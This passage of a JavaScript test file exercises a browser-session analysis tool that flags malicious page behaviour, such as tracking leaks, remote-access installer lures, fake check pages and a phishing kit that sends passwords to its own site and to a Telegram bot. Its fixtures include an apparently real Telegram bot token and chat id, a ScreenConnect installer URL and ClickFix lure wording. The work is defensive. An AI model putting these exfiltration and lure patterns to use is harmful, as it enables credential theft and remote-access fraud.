  const abi = (t) => { const b = Buffer.from(t, 'utf8'); const pad = (h) => h + '0'.repeat((64 - (h.length % 64)) % 64); return '0x' + (32).toString(16).padStart(64, '0') + b.length.toString(16).padStart(64, '0') + pad(b.toString('hex')); };
  const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) }, { event_id: 'N', type: 'navigation', timestamp_utc: iso(100), tab_id: 'TAB-1', url: u, page_url: u },
    { event_id: 'W0', type: 'websocket-open', timestamp_utc: iso(900), tab_id: 'TAB-1', page_url: u, request_id: 'ws1', url: 'wss://node.other.test/rpc' },
    { event_id: 'W1', type: 'websocket-frame-sent', timestamp_utc: iso(1000), tab_id: 'TAB-1', page_url: u, request_id: 'ws1', opcode: 1, payload: JSON.stringify({ jsonrpc: '2.0', id: 9, method: 'eth_call', params: [{ to: '0x' + 'ab'.repeat(20), data: '0x6d4ce63c' }, 'latest'] }) },
    { event_id: 'W2', type: 'websocket-frame-received', timestamp_utc: iso(1100), tab_id: 'TAB-1', page_url: u, request_id: 'ws1', opcode: 1, payload: JSON.stringify({ jsonrpc: '2.0', id: 9, result: abi(Buffer.from(CMD).toString('base64')) }) },
    { event_id: 'C1', type: 'clipboard-write-attempt', timestamp_utc: iso(5000), tab_id: 'TAB-1', page_url: u, content_text: CMD, content_length: CMD.length }];
  evs.forEach((e, i) => { e.event_sequence = i; }); const cm = model.buildCaseModel({ manifest: { case_id: 'TG' }, events: evs, artifacts: [] }); const es = cm.events || evs; const ob = model.deriveObservations(cm, es, model.extractIndicators(cm, es)); const v = model.verdictOf(ob);
  assert.equal(v.level, 'high'); const labels = v.tags.map((t) => t.label); assert.ok(labels.includes('contract read') && labels.includes('command from a contract'), 'the summary names what the contract returned: ' + labels.join(', ') + ' | ' + ob.filter((o) => o.weight !== 'info').map((o) => o.id).join(', '));
  const mixed = model.verdictOf([{ id: 'fingerprinting-probes', weight: 'notable', title: 'a', event_indexes: [] }, { id: 'fake-cloudflare-page', weight: 'notable', title: 'b', event_indexes: [] }, { id: 'contract-script-run', weight: 'high', title: 'c', event_indexes: [] }, { id: 'session-recording-service', weight: 'high', title: 'd', event_indexes: [] }]).tags.map((t) => t.label + ':' + t.weight);
  assert.deepEqual(mixed, ['script from a contract:high', 'session-recording service:high', 'fingerprinting probes:notable', 'Cloudflare-check wording:notable'], 'names of high-attention findings come first, each group in the order of the table: ' + mixed.join(', '));
  const tg = v.tags.find((t) => t.label === 'command from a contract'); assert.ok(tg.weight === 'high' && tg.observation.id === 'contract-read-returned-command'); }
console.log('case-model summary names for the findings, and for every finding that can be high ok');

// How a page was reached, after a Back that stayed in the page. On a recorded visit the analyst followed a footnote link
// (the address gained #cite_note-1), pressed Back (the address lost it again: no page was loaded), then clicked a link to another
// article; the report said that article was loaded because "the analyst went back". A history step that ends within the page, or
// that loads nothing, was kept waiting and given to the next page that loaded.
{ const t0 = Date.UTC(2026, 11, 8, 9, 0, 0); let k = 0; const at = (type, extra) => Object.assign({ event_id: 'H' + (++k), type: type, timestamp_utc: new Date(t0 + k * 1500).toISOString(), tab_id: 'TAB-1' }, extra || {});
  const A = 'https://site.example.org/wiki/A'; const B = 'https://site.example.org/wiki/B';
  const pagesOf = (list) => { const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'HB' }, events: evs, artifacts: [] }); return mm.tabs['TAB-1'].pages.filter((p) => !p.in_page).map((p) => [p.url, p.how && p.how.kind]); };
  const within = pagesOf([at('tab-created', { url: A, disposition: 'initial' }), at('analyst-navigation', { url: A }), at('did-navigate', { url: A, http_response_code: 200 }), at('did-navigate-in-page', { url: A + '#cite_note-1', is_main_frame: true }),
    at('analyst-history-navigation', { direction: 'back' }), at('did-navigate-in-page', { url: A, is_main_frame: true }), at('frame-requested-navigation', { url: B, reason: 'anchorClick', disposition: 'currentTab' }), at('did-navigate', { url: B, http_response_code: 200 })]);
  assert.deepEqual(within, [[A, 'analyst'], [B, 'anchorClick']], 'a Back that stayed in the page is not how the next page was reached: ' + JSON.stringify(within));
  const nothing = pagesOf([at('tab-created', { url: A, disposition: 'initial' }), at('analyst-navigation', { url: A }), at('did-navigate', { url: A, http_response_code: 200 }), at('analyst-history-navigation', { direction: 'forward' }), at('frame-requested-navigation', { url: B, reason: 'anchorClick', disposition: 'currentTab' }), at('did-navigate', { url: B, http_response_code: 200 })]);
  assert.deepEqual(nothing, [[A, 'analyst'], [B, 'anchorClick']], 'a history step that loaded nothing, followed by a link: ' + JSON.stringify(nothing));
  const real = pagesOf([at('tab-created', { url: A, disposition: 'initial' }), at('analyst-navigation', { url: A }), at('did-navigate', { url: A, http_response_code: 200 }), at('frame-requested-navigation', { url: B, reason: 'anchorClick', disposition: 'currentTab' }), at('did-navigate', { url: B, http_response_code: 200 }), at('analyst-history-navigation', { direction: 'back' }), at('did-navigate', { url: A, http_response_code: 200 })]);
  assert.deepEqual(real, [[A, 'analyst'], [B, 'anchorClick'], [A, 'history-back']], 'a Back that loads a page is still how that page was reached: ' + JSON.stringify(real)); }
console.log('case-model a Back that stays in the page is not given to the next page ok');

// Typed text that leaves for another site after a click. On two recorded visits the text typed into a site's search box
// went to another site's collection address in request bodies (13 and 18 requests) once the analyst had clicked a suggestion; the
// case listed it under Data flows and made no finding, because anything sent after a click was taken to be the form being sent.
// A click on a link is not a form being sent, and the requests were made by script to a site the form does not go to.
{ const t0 = Date.UTC(2026, 11, 8, 9, 30, 0); let k = 0; const at = (type, extra) => Object.assign({ event_id: 'TE' + (++k), type: type, timestamp_utc: new Date(t0 + k * 300).toISOString(), tab_id: 'TAB-1', page_url: 'https://www.shop-site.example/' }, extra || {});
  const TEXT = 'Lighthouse of Alexand'; const field = (v) => ({ name: 'search', type: 'search', value: v, value_length: v.length, sensitive: false }); const target = { tag: 'INPUT', selector: 'input#q', text: '', attributes: { name: 'search' }, accessible_name: 'Search the shop' };
  const typing = []; for (let n = 1; n <= TEXT.length; n++) typing.push(at('input', { is_trusted: true, target: target, field: field(TEXT.slice(0, n)) }));
  const head = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', { url: 'https://www.shop-site.example/', disposition: 'initial' }), at('did-navigate', { url: 'https://www.shop-site.example/', http_response_code: 200 })];
  const clk = () => at('click', { is_trusted: true, button: 0, x: 300, y: 80, target: { tag: 'SPAN', selector: 'span.suggestion', text: 'Ancient lighthouse in Egypt', attributes: {}, accessible_name: 'Ancient lighthouse in Egypt' } }); /* made when it is used, so that its time follows what came before it in the list */
  const post = (host, body, id) => at('network-request', { request_id: id, method: 'POST', url: 'https://' + host + '/v1/events', resource_type: 'Fetch', has_post_data: true, post_data: body });
  const run = (list) => { const evs = head.concat(typing, list); evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'TE' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const a = run([clk(), post('intake.metrics-site.example', JSON.stringify({ event: 'search', query: TEXT }), 'r1'), post('intake.metrics-site.example', JSON.stringify({ event: 'result', query: TEXT }), 'r2'),
    at('network-request', { request_id: 'r3', method: 'GET', url: 'https://maps.tiles-site.example/img/Lighthouse_of_Alexandria.png', resource_type: 'Image' }),
    at('network-request', { request_id: 'r4', method: 'GET', url: 'https://search.partner-site.example/results?q=Lighthouse+of+Alexand', resource_type: 'Document' })]);
  const f = a.filter((o) => o.id === 'typed-text-sent-elsewhere');
  assert.equal(f.length, 1, 'one finding, for the site the script sent the whole text to: ' + JSON.stringify(a.filter((o) => /typed/.test(o.id)).map((o) => [o.id, o.weight, o.title])));
  assert.equal(f[0].weight, 'notable'); assert.match(f[0].title, /^Text typed into "Search the shop" was sent to intake\.metrics-site\.example, a different site from the page \(www\.shop-site\.example\), after a click on the page$/); assert.match(f[0].detail, /2 requests carried the whole text \(21 characters\)/); assert.ok(!f[0].detail.includes(TEXT) && !f[0].title.includes(TEXT), 'the finding does not repeat the text');
  assert.ok(model.verdictOf(a).tags.some((t) => t.label === 'typed text sent to another site'), 'and it has a name in the summary');
  // sent before any click, it is the while-typing finding and not this one; sent to the page's own site, it is neither
  const b = run([post('intake.metrics-site.example', JSON.stringify({ query: TEXT }), 'r1'), clk()]); assert.ok(!b.some((o) => o.id === 'typed-text-sent-elsewhere') && b.some((o) => o.id === 'typed-text-sent-while-typing' && o.weight === 'notable'), 'before a click it is text sent while typing: ' + JSON.stringify(b.filter((o) => /typed/.test(o.id)).map((o) => [o.id, o.weight])));
  const d = run([Object.assign(clk(), { is_trusted: false }), post('intake.metrics-site.example', JSON.stringify({ query: TEXT }), 'r1')]); assert.ok(!d.some((o) => o.id === 'typed-text-sent-elsewhere') && d.some((o) => o.id === 'typed-text-sent-while-typing' && o.weight === 'notable'), 'a click a script dispatched does not end typing: ' + JSON.stringify(d.filter((o) => /typed/.test(o.id)).map((o) => [o.id, o.weight])));
  const c = run([clk(), post('api.shop-site.example', JSON.stringify({ query: TEXT }), 'r1')]); assert.ok(!c.some((o) => o.id === 'typed-text-sent-elsewhere'), 'the page\u2019s own site after a click is the site at work'); }
console.log('case-model typed text sent to another site after a click ok');

// The words of what the analyst clicked, or selected, in a request to another site just afterwards. Seen on recorded
// visits with known clicks: mixpanel.com's page sent cd[buttonText]=Get Started Free (and the element's class, tag and
// destination) to www.facebook.com 150 ms after the click on that button, and heap.io's sent "actionText":"Pricing Plans" with
// the element's CSS path to data.hockeystack.com 1.6 s after the click on that heading. The case followed typed text, addresses
// and stored values into requests, not what was clicked or selected, so neither was anywhere in it.
{ const t0 = Date.UTC(2026, 11, 8, 16, 0, 0); let ms = 0; const page_url = 'https://www.shop-site.example/pricing'; const at = (type, dt, extra) => { ms += dt; return Object.assign({ event_id: 'AW' + ms, type: type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: page_url }, extra || {}); };
  const el = (tag, text) => ({ tag: tag, selector: tag.toLowerCase(), text: text, attributes: {}, accessible_name: text }); const click = (dt, tag, text, extra) => at('click', dt, Object.assign({ is_trusted: true, button: 0, x: 10, y: 10, target: el(tag, text) }, extra || {}));
  const get = (dt, url, id) => at('network-request', dt, { request_id: id, method: 'GET', url: url, resource_type: 'Image' }); const post = (dt, url, body, id) => at('network-request', dt, { request_id: id, method: 'POST', url: url, resource_type: 'Fetch', has_post_data: true, post_data: body });
  const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', 100, { url: page_url, disposition: 'initial' }), at('did-navigate', 100, { url: page_url, http_response_code: 200 }),
    get(500, 'https://pixel.social-site.example/tr/?ev=PageView&dl=' + encodeURIComponent(page_url) + '&title=' + encodeURIComponent('Pricing Plans'), 'r0'), // the page's title, sent before any click
    click(3000, 'A', 'Get Started Free'), get(150, 'https://pixel.social-site.example/tr/?ev=SubscribedButtonClick&cd[buttonText]=Get%20Started%20Free&cd[buttonFeatures]=' + encodeURIComponent('{"innerText":"Get Started Free","tag":"a"}'), 'r1'),
    click(3000, 'H1', 'Pricing Plans'), get(200, 'https://pixel.social-site.example/tr/?ev=PageView&title=' + encodeURIComponent('Pricing Plans'), 'r2'), // the same words were already sent there before the click
    click(8000, 'A', 'Read the documentation'), at('selection', 40, { is_trusted: true, by: 'pointer', selection_length: 22, selection_text: 'Read the documentation', target: el('A', 'Read the documentation') }), /* the drag that clicked it also selected its words: one finding, the click's */ post(1560, 'https://track.other-site.example/send', JSON.stringify({ actions: [{ actionType: 'click', path: 'main a.cta', actionText: 'Read the documentation' }] }), 'r3'),
    click(8000, 'A', 'Compare all plans'), post(300, 'https://api.shop-site.example/events', JSON.stringify({ label: 'Compare all plans' }), 'r4'), // the page's own site
    click(8000, 'A', 'See customer stories'), post(300, 'https://replay.other-site.example/s', JSON.stringify({ snapshot: 'x'.repeat(20000) + 'See customer stories' }), 'r5'), // a large body: a page snapshot holds every word on the page
    click(8000, 'A', 'Talk to our sales team', { is_trusted: false }), post(300, 'https://track.other-site.example/send', JSON.stringify({ actionText: 'Talk to our sales team' }), 'r6'), // a click a script dispatched
    click(8000, 'A', 'Download the report'), post(7000, 'https://track.other-site.example/send', JSON.stringify({ actionText: 'Download the report' }), 'r7'), // seven seconds later
    at('selection', 8000, { is_trusted: true, by: 'pointer', selection_length: 32, selection_text: 'plain words that can be selected', target: el('P', 'A paragraph of plain words that can be selected with the pointer.') }), post(400, 'https://copy.tracker-site.example/c', JSON.stringify({ sel: 'plain words that can be selected', u: page_url }), 'r8')];
  evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'AW' }, events: evs, artifacts: [] }); const es = mm.events || evs; const cc = model.deriveCaptureChannels(mm, es); const rows = cc.words_after_action;
  assert.deepEqual(rows.map((r) => [r.kind, r.host, r.actions, r.requests]), [['click', 'pixel.social-site.example', 1, 1], ['click', 'track.other-site.example', 1, 1], ['selection', 'copy.tracker-site.example', 1, 1]], 'only the three that are words sent to another site after the action: ' + JSON.stringify(rows.map((r) => [r.kind, r.host, r.actions, r.requests, r.example])));
  assert.equal(rows[0].example, 'Get Started Free'); assert.equal(rows[0].first_after_ms, 150); assert.deepEqual(rows[0].wheres, ['in the address']); assert.deepEqual(rows[1].wheres, ['in the request body']);
  const ob = model.deriveObservations(mm, es, model.extractIndicators(mm, es)); const cl = ob.filter((o) => o.id === 'clicked-words-sent'); const se = ob.filter((o) => o.id === 'selected-text-sent');
  assert.equal(cl.length, 2); assert.equal(cl[0].weight, 'info'); assert.equal(cl[0].title, 'Words on what the analyst clicked were sent to pixel.social-site.example after the click'); assert.match(cl[0].detail, /“Get Started Free” was in the address of a request to pixel\.social-site\.example 150 ms after the click/); assert.match(cl[0].detail, /not that the click was the reason/);
  assert.equal(se.length, 1); assert.equal(se[0].weight, 'notable'); assert.equal(se[0].title, 'Text the analyst selected was sent to copy.tracker-site.example after it was selected'); assert.match(se[0].detail, /32 characters/); assert.ok(!se[0].detail.includes('plain words that can be selected') && !se[0].title.includes('plain words'), 'the finding does not repeat the selected text');
  assert.ok(model.verdictOf(ob).tags.some((t) => t.label === 'selected text sent to another site')); }
console.log('case-model words of what was clicked or selected, sent to another site ok');

// Short words on what was clicked. The words of a clicked element were followed only from 8 characters up, since a short
// word is also in addresses and names a page sends anyway. On webflow.com the page sent "webflowEventLabel":"Pricing" to
// log.intellimize.co 8 ms after the click on Pricing, and innerText "Blog" and cd[buttonText]=Blog to www.facebook.com after the
// click on Blog; neither was reported. A word of 3 to 7 characters now counts when it is a whole value in the request: a JSON string
// value or a whole parameter value, as written or URL-encoded.
{ const t0 = Date.UTC(2026, 11, 8, 17, 0, 0); let ms = 0; const page_url = 'https://www.shop-site.example/'; const at = (type, dt, extra) => { ms += dt; return Object.assign({ event_id: 'SW' + ms, type: type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: page_url }, extra || {}); };
  const click = (dt, text) => at('click', dt, { is_trusted: true, button: 0, x: 10, y: 10, target: { tag: 'A', selector: 'a', text: text, attributes: {}, accessible_name: text } });
  const post = (dt, url, body, id) => at('network-request', dt, { request_id: id, method: 'POST', url: url, resource_type: 'Fetch', has_post_data: true, post_data: body }); const get = (dt, url, id) => at('network-request', dt, { request_id: id, method: 'GET', url: url, resource_type: 'Image' });
  const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', 100, { url: page_url, disposition: 'initial' }), at('did-navigate', 100, { url: page_url, http_response_code: 200 }),
    click(3000, 'Pricing'), post(8, 'https://log.optimizer-site.example/logger', JSON.stringify({ actionId: '1796750406', clickTargetUrl: 'https://www.shop-site.example/pricing', eventLabel: 'Pricing', elementId: '920dcd7d' }), 'r1'),
    click(8000, 'Blog'), post(240, 'https://pixel.social-site.example/tr/', 'id=1&ev=SubscribedButtonClick&cd%5BbuttonFeatures%5D=%7B%22innerText%22%3A%22Blog%22%2C%22tag%22%3A%22a%22%7D&cd%5BbuttonText%5D=Blog&v=2', 'r2'),
    click(8000, 'Docs'), get(200, 'https://cdn.other-site.example/assets/Docs-icon.svg?name=Docs2&page=the-Docs', 'r3'), // inside other words: not a whole value
    click(8000, 'Free'), post(200, 'https://log.optimizer-site.example/logger', JSON.stringify({ plans: 'Freemium', note: 'Free trial' }), 'r4'), // part of longer values
    click(8000, 'Go'), post(200, 'https://log.optimizer-site.example/logger', JSON.stringify({ label: 'Go' }), 'r5'), // two characters
    click(8000, 'Help'), get(200, 'https://pixel.social-site.example/tr/?ev=Click&label=Help', 'r6')]; // a whole parameter value at the end of an address
  evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'SW' }, events: evs, artifacts: [] }); const es = mm.events || evs; const rows = model.deriveCaptureChannels(mm, es).words_after_action;
  assert.deepEqual(rows.map((r) => [r.host, r.actions, r.example, r.wheres.join('+')]), [['log.optimizer-site.example', 1, 'Pricing', 'in the request body'], ['pixel.social-site.example', 2, 'Blog', 'in the request body+in the address']], 'short words count only as whole values: ' + JSON.stringify(rows.map((r) => [r.host, r.actions, r.example, r.wheres])));
  const ob = model.deriveObservations(mm, es, model.extractIndicators(mm, es)).filter((o) => o.id === 'clicked-words-sent'); assert.equal(ob.length, 2); assert.match(ob[0].detail, /“Pricing” was in the request body of a request to log\.optimizer-site\.example 8 ms after the click/); assert.match(ob[0].detail, /as a whole value/); }
console.log('case-model short clicked words sent as whole values ok');

// A file a page offered that the recorder did not keep. With the case's download policy set to block, a page reported as a
// remote-tool lure ("PDF Viewer", one button) answered a click with ScreenConnect.ClientSetup.exe from a screenconnect.com host;
// the recorder refused the file, journaled download-blocked, and the case had no observation at all: the download findings were
// made from kept files only. A blocked file is still what the page delivered; and an installer of a remote-access tool is named.
{ const t0 = Date.UTC(2026, 11, 9, 1, 49, 0); let k = 0; const at = (type, extra) => Object.assign({ event_id: 'DB' + (++k), type: type, timestamp_utc: new Date(t0 + k * 500).toISOString(), tab_id: 'TAB-1', page_url: 'https://lure.example.org/inn/active.html' }, extra || {});
  const URL1 = 'https://orcasonline.screenconnect.com/Bin/ScreenConnect.ClientSetup.exe?e=Access&y=Guest&c=orc%20llc&c=&c=';
  const run = (list) => { const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', { url: 'https://lure.example.org/inn/active.html', disposition: 'initial' }), at('did-navigate', { url: 'https://lure.example.org/inn/active.html', http_response_code: 200 })].concat(list); evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'DB' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const blocked = (name, url, extra) => at('download-blocked', Object.assign({ download_id: 'DL-' + k, url: url, filename: name, suggested_filename: name, mime_type: 'application/octet-stream', total_bytes: 12846648, url_chain: [url], has_user_gesture: true, reason: 'case-policy-block-downloads' }, extra || {}));
  const a = run([at('download-will-begin', { url: URL1, suggested_filename: 'ScreenConnect.ClientSetup.exe' }), blocked('ScreenConnect.ClientSetup.exe', URL1)]);
  const exe = a.filter((o) => o.id === 'executable-like-download'); assert.equal(exe.length, 1, 'a blocked executable is reported: ' + JSON.stringify(a.map((o) => [o.id, o.weight, o.title])));
  assert.equal(exe[0].weight, 'high'); assert.equal(exe[0].title, 'File with an executable or archive extension offered and not kept: ScreenConnect.ClientSetup.exe'); assert.match(exe[0].detail, /12\.3 MiB|12,?846,?648/); assert.match(exe[0].detail, /orcasonline\.screenconnect\.com/); assert.match(exe[0].detail, /download policy blocks downloads, so the file was not fetched and has no hash/);
  const rmm = a.filter((o) => o.id === 'remote-access-tool-offered'); assert.equal(rmm.length, 1); assert.equal(rmm[0].weight, 'high'); assert.equal(rmm[0].title, 'Installer of a remote-access tool offered: ScreenConnect (ScreenConnect.ClientSetup.exe)'); assert.match(rmm[0].detail, /by its file name and its host/); assert.match(rmm[0].detail, /does not show who/);
  const tags = model.verdictOf(a).tags.map((t) => t.label); assert.ok(tags.includes('executable or archive download') && tags.includes('remote-access tool installer'), tags.join(', '));
  const b = run([blocked('invoice.pdf', 'https://files.example.org/invoice.pdf', { total_bytes: 20480 }), blocked('AnyDesk.exe', 'https://dl.example.org/tools/AnyDesk.exe', { reason: 'case-download-limit' })]);
  assert.ok(b.some((o) => o.id === 'file-download' && o.weight === 'info' && o.title === 'File offered and not kept: invoice.pdf'), 'an ordinary file that was blocked is information: ' + JSON.stringify(b.map((o) => [o.id, o.title])));
  assert.ok(b.some((o) => o.id === 'remote-access-tool-offered' && /AnyDesk \(AnyDesk\.exe\)/.test(o.title) && /by its file name/.test(o.detail) && !/and its host/.test(o.detail)), 'a tool known by its file name only says so'); assert.ok(b.some((o) => o.id === 'executable-like-download' && /not kept \(case-download-limit\)/.test(o.detail)));
  assert.ok(!run([blocked('report-2026.pdf', 'https://anydesk-reviews.example.org/report-2026.pdf', { total_bytes: 9000 })]).some((o) => o.id === 'remote-access-tool-offered'), 'a document from a host that only names a tool is not an installer'); }
console.log('case-model a file offered and not kept, and remote-access tool installers ok');

// A phishing kit driven to the end with decoy values (an Instagram-styled sign-in on a vote-contest lure). Its script posts the
// address and password to the kit's own login.php when "Log in" is pressed (no form is submitted), and the browser then asks
// api.telegram.org/bot<id>:<token>/sendMessage with both in the address. The case said the password "was sent ... before the form was
// submitted" for both hosts, which reads as sent while typing although the button had been pressed; and nothing named the Telegram bot.
{ const t0 = Date.UTC(2026, 11, 9, 2, 6, 0); let k = 0; const page_url = 'https://vote.lure-site.example/en/1'; const at = (type, extra) => Object.assign({ event_id: 'TB' + (++k), type: type, timestamp_utc: new Date(t0 + k * 300).toISOString(), tab_id: 'TAB-1', page_url: page_url }, extra || {});
  const pw = { tag: 'INPUT', selector: 'input#p', text: '', attributes: { type: 'password', name: 'password' }, accessible_name: 'Password' };
  const sent = (host, where, extra) => at('typed-secret-sent', Object.assign({ field_label: 'password', host: host, page_host: 'vote.lure-site.example', same_site: host.indexOf('lure-site.example') >= 0, where: where, encoding: 'as written', whole_value: true, value_length: 15, before_submit: true }, extra || {}));
  const TG = 'https://api.telegram.org/bot9287791747:AAFm7asZRxEuHYLE9DYKrRXx8-gsBsmcCnk/sendMessage?chat_id=6428674448&text=%F0%9F%9A%A8+Alert';
  const head = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', { url: page_url, disposition: 'initial' }), at('did-navigate', { url: page_url, http_response_code: 200 }), at('input', { is_trusted: true, target: pw, field: { name: 'password', type: 'password', value_length: 15, sensitive: true } })];
  const run = (list) => { const evs = head.concat(list); evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'TB' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const click = () => at('click', { is_trusted: true, button: 0, x: 400, y: 300, target: { tag: 'BUTTON', selector: 'button', text: 'Log in', attributes: {}, accessible_name: 'Log in' } });
  const a = run([click(), at('network-request', { request_id: 'r1', method: 'POST', url: 'https://vote.lure-site.example/en/info/login.php', resource_type: 'XHR', has_post_data: true }), sent('vote.lure-site.example', 'in the body'), at('network-request', { request_id: 'r2', method: 'GET', url: TG, resource_type: 'Document' }), sent('api.telegram.org', 'in the address', { encoding: 'inside URL-encoding' })]);
  const own = a.filter((o) => /typed-secret/.test(o.id) && /sent to vote\.lure-site\.example/.test(o.title)); assert.ok(own.length === 1 && own[0].id === 'typed-secret-sent' && own[0].weight === 'info' && own[0].title === 'Text typed into "password" was sent to vote.lure-site.example, the page’s own site, after a click on “Log in”', 'to the page’s own site after a click is what a sign-in does: ' + JSON.stringify(own.map((o) => [o.id, o.weight, o.title])));
  const tg = a.filter((o) => /typed-secret/.test(o.id) && /telegram/.test(o.title)); assert.ok(tg.length === 1 && tg[0].id === 'typed-secret-sent-after-click' && tg[0].weight === 'high' && tg[0].title === 'Text typed into "password" was sent to api.telegram.org, a different site from the page (vote.lure-site.example), after a click on “Log in”', 'to another site after a click is high, and says after which click: ' + JSON.stringify(tg.map((o) => [o.id, o.weight, o.title]))); assert.match(tg[0].detail, /No form was submitted/);
  const bot = a.filter((o) => o.id === 'bot-message-sent'); assert.equal(bot.length, 1, JSON.stringify(a.map((o) => o.id))); assert.equal(bot[0].weight, 'high'); assert.equal(bot[0].title, 'The page sent a message through a Telegram bot (bot 9287791747, chat 6428674448)'); assert.match(bot[0].detail, /sendMessage/); assert.ok(!JSON.stringify(bot[0]).includes('AAFm7asZRxEuHYLE9DYKrRXx8'), 'the finding does not repeat the bot’s token'); assert.match(bot[0].detail, /typed into a field whose value the recorder does not keep/);
  const tags = model.verdictOf(a).tags.map((t) => t.label); assert.ok(tags.includes('message through a Telegram or Discord bot') && tags.includes('typed secret sent to another site'), tags.join(', '));
  // sent with no click before it, it is still "while typing"; a webhook of the other kind, with nothing typed, is notable
  const b = run([sent('collector.other-site.example', 'in the body', { same_site: false }), at('network-request', { request_id: 'r3', method: 'POST', url: 'https://discord.com/api/webhooks/123456789012345678/abcDEFtokenTOKENtokenTOKEN_x', resource_type: 'Fetch', has_post_data: true, post_data: '{"content":"visit"}' })]);
  assert.ok(b.some((o) => o.id === 'typed-secret-sent-while-typing' && o.weight === 'high' && /before the form was submitted/.test(o.title)), JSON.stringify(b.filter((o) => /typed/.test(o.id)).map((o) => [o.id, o.title])));
  const dc = b.find((o) => o.id === 'bot-message-sent'); assert.ok(dc && dc.weight === 'notable' && dc.title === 'The page sent a message through a Discord webhook (webhook 123456789012345678)' && !JSON.stringify(dc).includes('abcDEFtoken'), JSON.stringify(dc && [dc.weight, dc.title])); }
console.log('case-model a secret sent after a click, and messages through a Telegram bot or a Discord webhook ok');
// The dialog finding's title read "Page opened a alert dialog", and "a dialog dialog" when the kind was not recorded
{ const t0 = Date.UTC(2026, 11, 9, 3, 0, 0); const mk = (extra, k) => Object.assign({ event_id: 'DG' + k, type: 'javascript-dialog', timestamp_utc: new Date(t0 + k * 500).toISOString(), tab_id: 'TAB-1', message: 'Incorrect code' }, extra);
  const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, mk({ dialog_type: 'alert' }, 1), mk({ dialog_type: 'confirm' }, 2), mk({}, 3)]; evs.forEach((e, i) => { e.event_sequence = i; });
  const mm = model.buildCaseModel({ manifest: { case_id: 'DG' }, events: evs, artifacts: [] }); const es = mm.events || evs; const titles = model.deriveObservations(mm, es, model.extractIndicators(mm, es)).filter((o) => o.id === 'javascript-dialog').map((o) => o.title);
  assert.deepEqual(titles, ['Page opened an alert dialog', 'Page opened a confirm dialog', 'Page opened a dialog']); }
console.log('case-model dialog titles ok');
// A real case (a fishing-charter site, a video player in a frame from a video site, a fake check in a frame from a kit's
// host) was reported as "Fake Google window drawn inside <site>" (high) and "ClickFix instructions in a frame from <kit host>,
// <video site>". The fake window was the player frame's own script data, taken as its text after the recorder had left the page at
// finish (a frame that is no longer drawn gives its script source as text; fixed in the page hook, test-fixtures/lure-text-unrendered-test.js);
// and every lure finding of a tab named every frame that had shown any lure wording.
{ const t0 = Date.UTC(2026, 11, 9, 1, 54, 0); let k = 0; const page_url = 'https://charters.site.example/'; const at = (type, extra) => Object.assign({ event_id: 'LT' + (++k), type: type, timestamp_utc: new Date(t0 + k * 400).toISOString(), tab_id: 'TAB-1', page_url: page_url }, extra || {});
  const lure = (frameUrl, fams, extra) => at('lure-text-detected', Object.assign({ frame: frameUrl ? 'subframe' : 'main', frame_url: frameUrl || page_url, origin: new URL(frameUrl || page_url).origin, text_length: 600, families: fams.map((f) => f[0]), matches: fams.map((f) => (f[2] ? { family: f[0], text: f[1], provider: f[2] } : { family: f[0], text: f[1] })) }, extra || {}));
  const head = () => [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', { url: page_url, disposition: 'initial' }), at('did-navigate', { url: page_url, http_response_code: 200 })];
  const run = (list) => { k = 0; const evs = head().concat(list()); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'LT' }, events: evs, artifacts: [] }); const es = mm.events || evs; return { o: model.deriveObservations(mm, es, model.extractIndicators(mm, es)), es: es }; };
  const GOOGLE = 'webCommandMetadata":{"url":"https://accounts.google.com/ServiceLogin?service=youtube';
  const a = run(() => [lure('https://check.kit-host.example/embed', [['clickfix-instructions', 'please complete steps: 1. Press & hold Win + R'], ['fake-captcha', 'Verify you are human']]), lure('https://meet.other-host.example/w', [['fake-meeting', 'Can’t join the meeting. Update to join']]), at('finish-page-left', { by: 'recorder' }), at('did-navigate', { url: 'about:blank', page_url: 'about:blank' }),
    lure('https://player.video-site.example/embed/x', [['fake-browser-window', GOOGLE, 'Google']], { page_url: 'about:blank', text_length: 442720 }), lure('https://check.kit-host.example/embed', [['fake-error-fix', 'function fix() { return "How to fix" }']], { page_url: 'about:blank', text_length: 281293 })]);
  assert.ok(!a.o.some((o) => o.id === 'browser-in-the-browser' || o.id === 'fake-error-fix-lure'), 'the text of a frame taken after the page was left at finish is not used: ' + JSON.stringify(a.o.filter((o) => /browser|lure|clickfix|captcha/.test(o.id)).map((o) => o.title)));
  // The same late event from a recorder that reads an undrawn frame from its elements only (marked text_source) is used, and the finding says how the words were read
